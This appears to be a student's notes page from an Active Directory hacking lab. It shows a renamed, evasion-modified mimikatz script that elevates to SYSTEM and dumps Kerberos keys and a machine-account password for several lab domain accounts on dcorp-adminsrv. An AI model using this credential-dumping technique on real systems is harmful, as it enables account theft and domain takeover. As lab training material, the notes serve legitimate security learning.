## [[Lab Structure]]

[[Lab Hash]]
## Learning Objective
[[LO1]]
[[LO2]]
[[LO3]]
[[LO4]]
[[LO5]]
[[LO6]]
[[LO7]]
[[LO8]]
[[L09]]
## Flag
[[Flag 1]]
[[Flag 2]]
[[Flag 3]]
[[Flag 4]]
[[Flag 5]]
[[Flag 10]]
[[Flag 11-17]]


```
[dcorp-adminsrv]: PS C:\Program Files> .\Invoke-TheKatEx-keys-stdx.ps1

  .#####.   mimikatz 2.2.0 (x64) #19041 Dec 22 2025 10:45:45
 .## ^ ##.  "A La Vie, A L'Amour" - (oe.eo)
 ## / \ ##  /*** Benjamin DELPY `gentilkiwi` ( benjamin@gentilkiwi.com )
 ## \ / ##       > https://blog.gentilkiwi.com/mimikatz
 '## v ##'       Vincent LE TOUX             ( vincent.letoux@gmail.com )
  '#####'        > https://pingcastle.com / https://mysmartlogon.com ***/

mimikatz(powershell) # token::evasive-elevate
Token Id  : 0
User name :
SID name  : NT AUTHORITY\SYSTEM

596     {0;000003e7} 1 D 16131          NT AUTHORITY\SYSTEM     S-1-5-18        (04g,21p)       Primary
 -> Impersonated !
 * Process Token : {0;007907a4} 0 D 7933588     dcorp\student668        S-1-5-21-719815819-3726368948-3917688648-47168  (10g,24p)       Primary
 * Thread Token  : {0;000003e7} 1 D 8054858     NT AUTHORITY\SYSTEM     S-1-5-18        (04g,21p)       Impersonation (Delegation)

mimikatz(powershell) # sekurlsa::evasive-ekeys

Authentication Id : 0 ; 996 (00000000:000003e4)
Session           : Service from 0
User Name         : DCORP-ADMINSRV$
Domain            : dcorp
Logon Server      : (null)
Logon Time        : 3/25/2026 5:35:41 AM
SID               : S-1-5-20

         * Username : dcorp-adminsrv$
         * Domain   : DOLLARCORP.MONEYCORP.LOCAL
         * Password : (null)
         * Key List :
           des_cbc_md4       e9513a0ac270264bb12fb3b3ff37d7244877d269a97c7b3ebc3f6f78c382eb51
           des_cbc_md4       b5f451985fd34d58d5120816d31b5565
           des_cbc_md4       b5f451985fd34d58d5120816d31b5565
           des_cbc_md4       b5f451985fd34d58d5120816d31b5565
           des_cbc_md4       b5f451985fd34d58d5120816d31b5565
           des_cbc_md4       b5f451985fd34d58d5120816d31b5565

Authentication Id : 0 ; 21225 (00000000:000052e9)
Session           : Interactive from 0
User Name         : UMFD-0
Domain            : Font Driver Host
Logon Server      : (null)
Logon Time        : 3/25/2026 5:35:41 AM
SID               : S-1-5-96-0-0

         * Username : DCORP-ADMINSRV$
         * Domain   : dollarcorp.moneycorp.local
         * Password : Q:hFT'!FUXP6E_2)CK dxm2vl*'N>a;z-NIMogeiBtHMtjgw@,Lx:YD.="5G[e  Y+wN@^44>IT@sd^DxQ4HWRY6%208?lTEbU`u.H0d%zYIW/d@QaT7Ztd'
         * Key List :
           des_cbc_md4       82ecf869176628379da0ae884b582c36fc2215ef7e8e3e849d720847299257ff
           des_cbc_md4       3f3532b2260c2851bf57e8b5573f7593
           des_cbc_md4       b5f451985fd34d58d5120816d31b5565
           des_cbc_md4       b5f451985fd34d58d5120816d31b5565
           des_cbc_md4       b5f451985fd34d58d5120816d31b5565
           des_cbc_md4       b5f451985fd34d58d5120816d31b5565
           des_cbc_md4       b5f451985fd34d58d5120816d31b5565

Authentication Id : 0 ; 285563 (00000000:00045b7b)
Session           : RemoteInteractive from 2
User Name         : srvadmin
Domain            : dcorp
Logon Server      : DCORP-DC
Logon Time        : 3/25/2026 5:35:58 AM
SID               : S-1-5-21-719815819-3726368948-3917688648-1115

         * Username : srvadmin
         * Domain   : DOLLARCORP.MONEYCORP.LOCAL
         * Password : (null)
         * Key List :
           des_cbc_md4       145019659e1da3fb150ed94d510eb770276cfbd0cbd834a4ac331f2effe1dbb4
           des_cbc_md4       a98e18228819e8eec3dfa33cb68b0728
           des_cbc_md4       a98e18228819e8eec3dfa33cb68b0728
           des_cbc_md4       a98e18228819e8eec3dfa33cb68b0728
           des_cbc_md4       a98e18228819e8eec3dfa33cb68b0728
           des_cbc_md4       a98e18228819e8eec3dfa33cb68b0728

Authentication Id : 0 ; 191811 (00000000:0002ed43)
Session           : Interactive from 2
User Name         : UMFD-2
Domain            : Font Driver Host
Logon Server      : (null)
Logon Time        : 3/25/2026 5:35:51 AM
SID               : S-1-5-96-0-2

         * Username : DCORP-ADMINSRV$
         * Domain   : dollarcorp.moneycorp.local
         * Password : Q:hFT'!FUXP6E_2)CK dxm2vl*'N>a;z-NIMogeiBtHMtjgw@,Lx:YD.="5G[e  Y+wN@^44>IT@sd^DxQ4HWRY6%208?lTEbU`u.H0d%zYIW/d@QaT7Ztd'
         * Key List :
           des_cbc_md4       82ecf869176628379da0ae884b582c36fc2215ef7e8e3e849d720847299257ff
           des_cbc_md4       3f3532b2260c2851bf57e8b5573f7593
           des_cbc_md4       b5f451985fd34d58d5120816d31b5565
           des_cbc_md4       b5f451985fd34d58d5120816d31b5565
           des_cbc_md4       b5f451985fd34d58d5120816d31b5565
           des_cbc_md4       b5f451985fd34d58d5120816d31b5565
           des_cbc_md4       b5f451985fd34d58d5120816d31b5565

Authentication Id : 0 ; 59189 (00000000:0000e735)
Session           : Service from 0
User Name         : appadmin
Domain            : dcorp
Logon Server      : DCORP-DC
Logon Time        : 3/25/2026 5:35:46 AM
SID               : S-1-5-21-719815819-3726368948-3917688648-1117

         * Username : appadmin
         * Domain   : DOLLARCORP.MONEYCORP.LOCAL
         * Password : (null)
         * Key List :
           des_cbc_md4       68f08715061e4d0790e71b1245bf20b023d08822d2df85bff50a0e8136ffe4cb
           des_cbc_md4       d549831a955fee51a43c83efb3928fa7
           des_cbc_md4       d549831a955fee51a43c83efb3928fa7
           des_cbc_md4       d549831a955fee51a43c83efb3928fa7
           des_cbc_md4       d549831a955fee51a43c83efb3928fa7
           des_cbc_md4       d549831a955fee51a43c83efb3928fa7

Authentication Id : 0 ; 57641 (00000000:0000e129)
Session           : Service from 0
User Name         : websvc
Domain            : dcorp
Logon Server      : DCORP-DC
Logon Time        : 3/25/2026 5:35:46 AM
SID               : S-1-5-21-719815819-3726368948-3917688648-1114

         * Username : websvc
         * Domain   : DOLLARCORP.MONEYCORP.LOCAL
         * Password : (null)
         * Key List :
           des_cbc_md4       2d84a12f614ccbf3d716b8339cbbe1a650e5fb352edc8e879470ade07e5412d7
           des_cbc_md4       cc098f204c5887eaa8253e7c2749156f
           des_cbc_md4       cc098f204c5887eaa8253e7c2749156f
           des_cbc_md4       cc098f204c5887eaa8253e7c2749156f
           des_cbc_md4       cc098f204c5887eaa8253e7c2749156f
           des_cbc_md4       cc098f204c5887eaa8253e7c2749156f

Authentication Id : 0 ; 21192 (00000000:000052c8)
Session           : Interactive from 1
User Name         : UMFD-1
Domain            : Font Driver Host
Logon Server      : (null)
Logon Time        : 3/25/2026 5:35:41 AM
SID               : S-1-5-96-0-1

         * Username : DCORP-ADMINSRV$
         * Domain   : dollarcorp.moneycorp.local
         * Password : Q:hFT'!FUXP6E_2)CK dxm2vl*'N>a;z-NIMogeiBtHMtjgw@,Lx:YD.="5G[e  Y+wN@^44>IT@sd^DxQ4HWRY6%208?lTEbU`u.H0d%zYIW/d@QaT7Ztd'
         * Key List :
           des_cbc_md4       82ecf869176628379da0ae884b582c36fc2215ef7e8e3e849d720847299257ff
           des_cbc_md4       3f3532b2260c2851bf57e8b5573f7593
           des_cbc_md4       b5f451985fd34d58d5120816d31b5565
           des_cbc_md4       b5f451985fd34d58d5120816d31b5565
           des_cbc_md4       b5f451985fd34d58d5120816d31b5565
           des_cbc_md4       b5f451985fd34d58d5120816d31b5565
           des_cbc_md4       b5f451985fd34d58d5120816d31b5565

Authentication Id : 0 ; 999 (00000000:000003e7)
Session           : UndefinedLogonType from 0
User Name         : DCORP-ADMINSRV$
Domain            : dcorp
Logon Server      : (null)
Logon Time        : 3/25/2026 5:35:41 AM
SID               : S-1-5-18

         * Username : dcorp-adminsrv$
         * Domain   : DOLLARCORP.MONEYCORP.LOCAL
         * Password : (null)
         * Key List :
           des_cbc_md4       e9513a0ac270264bb12fb3b3ff37d7244877d269a97c7b3ebc3f6f78c382eb51
           des_cbc_md4       b5f451985fd34d58d5120816d31b5565
           des_cbc_md4       b5f451985fd34d58d5120816d31b5565
           des_cbc_md4       b5f451985fd34d58d5120816d31b5565
           des_cbc_md4       b5f451985fd34d58d5120816d31b5565
           des_cbc_md4       b5f451985fd34d58d5120816d31b5565
```